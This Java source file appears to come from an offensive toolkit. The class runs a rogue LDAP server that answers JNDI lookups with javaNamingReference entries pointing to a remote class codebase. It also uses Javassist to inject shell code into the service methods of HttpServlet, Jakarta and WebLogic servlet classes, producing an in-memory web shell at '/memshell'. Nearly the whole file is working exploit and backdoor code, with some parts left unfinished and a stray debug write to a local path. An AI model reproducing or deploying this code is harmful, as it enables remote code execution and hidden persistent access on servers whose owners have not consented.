package com.feishu.client.payload.java.plugin;

import com.unboundid.ldap.listener.InMemoryDirectoryServer;
import com.unboundid.ldap.listener.interceptor.InMemoryInterceptedSearchResult;
import com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor;
import com.unboundid.ldap.sdk.Entry;
import com.unboundid.ldap.sdk.LDAPResult;
import com.unboundid.ldap.sdk.ResultCode;
import java.io.FileOutputStream;
import java.net.Inet4Address;
import java.net.InetAddress;
import java.net.NetworkInterface;
import java.net.ServerSocket;
import java.net.URLDecoder;
import java.net.URLEncoder;
import java.util.ArrayList;
import java.util.Base64;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import javassist.ByteArrayClassPath;
import javassist.ClassPool;
import javassist.CtClass;
import javassist.CtField;
import javassist.CtMethod;
import com.feishu.client.core.AppConstants;
import com.feishu.client.utils.Utils;

public class tset extends InMemoryOperationInterceptor {
    public static String action;
    public static String antiAgent;
    public static String decryptor;
    private Map<String, Object> taskResult;
    private static final String LDAP_BASE = "dc=example,dc=com";
    private static String backAddress;
    private List<String> codeBaseList;
    private String serverType;
    public static String path = "/memshell";
    public static String port = "1389";
    public static String decryptorName = "Decrypt";
    private static Map<String, Map<String, Object>> targetClasses = new HashMap();
    private static Map<String, String> byteCodeMap = new HashMap();
    private static String responseBody = "HTTP/1.1 200 OK\r\nCache-Control: private, max-age=0, no-cache\r\nContent-Length: %d\r\nContent-Type: application/java-vm\r\n\r\n";

    public tset(String serverType, List codeBaseList) {
        this.serverType = serverType;
        this.codeBaseList = codeBaseList;
    }

    public tset(List codeBaseList) {
        this.codeBaseList = codeBaseList;
    }

    public tset() {
    }

    /**
     * 执行 execute 相关数据或状态。
     *
     * @param taskResult taskResult 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public void execute(Map<String, Object> taskResult) throws Exception {
        System.out.println("execute");
        this.taskResult = taskResult;
        if (action.equals(AppConstants.ACTION_START)) {
            List<String> codeBaseList = new ArrayList<>();
            new tset("web", codeBaseList);
        } else if (action.equals("stop")) {
            InMemoryDirectoryServer ldapServer = (InMemoryDirectoryServer) this.taskResult.get("ldapServer");
            ldapServer.shutDown(true);
            this.taskResult.remove("ldapServer");
            ServerSocket webServer = (ServerSocket) this.taskResult.get("webServer");
            webServer.close();
            taskResult.put("running", "false");
        }
    }

    /**
     * 处理 main 业务逻辑。
     *
     * @param args args 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static void main(String[] args) throws Exception {
        new tset().execute(null);
    }

    /**
     * 初始化 initCodeBase 相关数据或状态。
     *
     * @param webListenPort webListenPort 参数
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private void initCodeBase(int webListenPort) throws Exception {
        String[] ips = getInnerIp().split(" ");
        if (ips.length == 0) {
            throw new Exception("error in getting local ip");
        }
        for (String ip : ips) {
            this.codeBaseList.add(String.format("http://%s:%d/", ip, Integer.valueOf(webListenPort)));
        }
    }

    /**
     * 获取 getCodeBase 相关数据或状态。
     *
     * @param serverAddr serverAddr 参数
     * @return 处理后的结果数据
     */
    private String getCodeBase(String serverAddr) {
        for (String codeBase : this.codeBaseList) {
            if (codeBase.indexOf(serverAddr) > 0) {
                return codeBase;
            }
        }
        return null;
    }

    /**
     * 处理 processSearchResult 相关数据或状态。
     *
     * @param result result 参数
     */
    @Override // com.unboundid.ldap.listener.interceptor.InMemoryOperationInterceptor
    public void processSearchResult(InMemoryInterceptedSearchResult result) {
        String serverAddress = result.getConnectedAddress();
        backAddress = serverAddress + ":" + result.getConnectedPort();
        String requestPath = result.getRequest().getBaseDN();
        System.out.println("requestPath:" + requestPath);
        String[] pathPartArr = requestPath.split("/");
        String payloadName = pathPartArr[0];
        String firstParam = pathPartArr[1];
        System.out.println("ldap className:" + payloadName);
        StringBuilder paramsBody = new StringBuilder();
        for (int i = 2; i < pathPartArr.length; i++) {
            String pathPart = pathPartArr[i];
            paramsBody.append(URLDecoder.decode(pathPart));
        }
        System.out.println(paramsBody.toString());
        System.out.println(paramsBody.length());
        Entry entry = new Entry(payloadName);
        try {
            entry.addAttribute("javaClassName", Utils.getRandomAlpha(10));
            String codeBase = getCodeBase(serverAddress) + firstParam + "/" + URLEncoder.encode(paramsBody.toString());
            if (!codeBase.endsWith("/")) {
                codeBase = codeBase + "/";
            }
            entry.addAttribute("javaCodeBase", codeBase);
            System.out.println("codebase:" + codeBase);
            entry.addAttribute("objectClass", "javaNamingReference");
            entry.addAttribute("javaFactory", payloadName);
            result.sendSearchEntry(entry);
            result.setResult(new LDAPResult(0, ResultCode.SUCCESS));
            this.taskResult.put("result", this.taskResult.get("result") + "\n[LDAP] Sending LDAP Entry with " + payloadName);
        } catch (Exception e1) {
            e1.printStackTrace();
        }
    }

    /**
     * 获取 getInnerIp 相关数据或状态。
     *
     * @return 处理后的结果数据
     */
    private String getInnerIp() {
        String ips = "";
        try {
            Enumeration<NetworkInterface> netInterfaces = NetworkInterface.getNetworkInterfaces();
            while (netInterfaces.hasMoreElements()) {
                NetworkInterface netInterface = netInterfaces.nextElement();
                Enumeration<InetAddress> addresses = netInterface.getInetAddresses();
                while (addresses.hasMoreElements()) {
                    InetAddress ip = addresses.nextElement();
                    if (ip != null && (ip instanceof Inet4Address)) {
                        ips = ips + ip.getHostAddress() + " ";
                    }
                }
            }
        } catch (Exception e) {
        }
        return ips.replace("127.0.0.1", "").trim();
    }

    /**
     * 处理 warpDispatcher 业务逻辑。
     *
     * @param dispatcherName dispatcherName 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private byte[] warpDispatcher(String dispatcherName) throws Exception {
        byte[] classBody = Base64.getDecoder().decode(byteCodeMap.get(dispatcherName));
        Map<String, String> params = new HashMap<>();
        params.put("backAddress", backAddress);
        return getParamedClass(dispatcherName, classBody, params);
    }

    /**
     * 处理 warpMemShell 业务逻辑。
     *
     * @param targetClassName targetClassName 参数
     * @param targetClassBody targetClassBody 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    private static byte[] warpMemShell(String targetClassName, String targetClassBody) throws Exception {
        String targetClassName2 = targetClassName.replace(".class", "").replace("/", AppConstants.PACKAGE_SEPARATOR).replaceFirst(AppConstants.PACKAGE_SEPARATOR, "");
        String targetClassBody2 = URLDecoder.decode(targetClassBody);
        System.out.println("targetClassName:" + targetClassName2);
        System.out.println("targetClassBytes:" + Base64.getDecoder().decode(targetClassBody2).length);
        ClassPool cp = ClassPool.getDefault();
        cp.insertClassPath(new ByteArrayClassPath(targetClassName2, Base64.getDecoder().decode(targetClassBody2)));
        CtClass targetClass = cp.get(targetClassName2);
        System.out.println("targetClassName:" + targetClass.toString());
        Map<String, Object> map = targetClasses.get(targetClassName2);
        System.out.println("targetClassMap:" + map);
        String methodName = map.get("methodName").toString();
        List<String> paramList = (List) map.get("paramList");
        List<CtClass> paramClasses = new ArrayList<>();
        for (String className : paramList) {
            CtClass ctClass = cp.get(className);
            paramClasses.add(ctClass);
        }
        System.out.println("targetClass:" + targetClass);
        CtMethod ctMethod = targetClass.getDeclaredMethod(methodName, (CtClass[]) paramClasses.toArray(new CtClass[paramClasses.size()]));
        ctMethod.insertBefore(String.format(com.feishu.client.core.Constants.shellCodeWithDecrypt, path, decryptor, "Decrypt"));
        targetClass.detach();
        byte[] hackedClass = targetClass.toBytecode();
        Map<String, String> injectParam = new HashMap<>();
        injectParam.put("className", targetClassName2);
        injectParam.put("classBody", Base64.getEncoder().encodeToString(hackedClass));
        FileOutputStream os = new FileOutputStream("D:/fuck.class");
        os.write(getParamedClass("MemShell", Base64.getDecoder().decode(byteCodeMap.get("MemShell")), injectParam));
        os.flush();
        os.close();
        return getParamedClass("MemShell", Base64.getDecoder().decode(byteCodeMap.get("MemShell")), injectParam);
    }

    /**
     * 获取 getParamedClass 相关数据或状态。
     *
     * @param className className 参数
     * @param classBody classBody 参数
     * @param paramsObj paramsObj 参数
     * @return 处理后的结果数据
     * @throws Exception 调用过程中发生业务处理异常时抛出
     */
    public static byte[] getParamedClass(String className, byte[] classBody, Map<String, String> paramsObj) throws Exception {
        ClassPool cp = ClassPool.getDefault();
        cp.insertClassPath(new ByteArrayClassPath(className, classBody));
        CtClass PocCls = cp.get(className);
        for (String name : paramsObj.keySet()) {
            String value = paramsObj.get(name);
            CtField ctField = PocCls.getDeclaredField(name);
            PocCls.removeField(ctField);
            PocCls.addField(ctField, CtField.Initializer.constant(value));
        }
        PocCls.setName(className);
        PocCls.detach();
        return PocCls.toBytecode();
    }

    /**
     * 初始化 initMemshellTargetClassMap 相关数据或状态。
     *
     */
    private static void initMemshellTargetClassMap() {
        Map<String, Object> targetClassJavaxMap = new HashMap<>();
        targetClassJavaxMap.put("methodName", AppConstants.FIELD_SERVICE);
        List<String> paramJavaxClsStrList = new ArrayList<>();
        paramJavaxClsStrList.add("javax.servlet.ServletRequest");
        paramJavaxClsStrList.add("javax.servlet.ServletResponse");
        targetClassJavaxMap.put("paramList", paramJavaxClsStrList);
        targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        Map<String, Object> targetClassJakartaMap = new HashMap<>();
        targetClassJakartaMap.put("methodName", AppConstants.FIELD_SERVICE);
        List<String> paramJakartaClsStrList = new ArrayList<>();
        paramJakartaClsStrList.add("jakarta.servlet.ServletRequest");
        paramJakartaClsStrList.add("jakarta.servlet.ServletResponse");
        targetClassJakartaMap.put("paramList", paramJakartaClsStrList);
        targetClasses.put("javax.servlet.http.HttpServlet", targetClassJavaxMap);
        targetClasses.put("jakarta.servlet.http.HttpServlet", targetClassJakartaMap);
        Map<String, Object> targetClassWeblogicMap = new HashMap<>();
        targetClassWeblogicMap.put("methodName", "execute");
        List<String> paramWeblogicClsStrList = new ArrayList<>();
        paramWeblogicClsStrList.add("javax.servlet.ServletRequest");
        paramWeblogicClsStrList.add("javax.servlet.ServletResponse");
        targetClassWeblogicMap.put("paramList", paramWeblogicClsStrList);
        targetClasses.put("weblogic.servlet.internal.ServletStubImpl", targetClassWeblogicMap);
    }
}
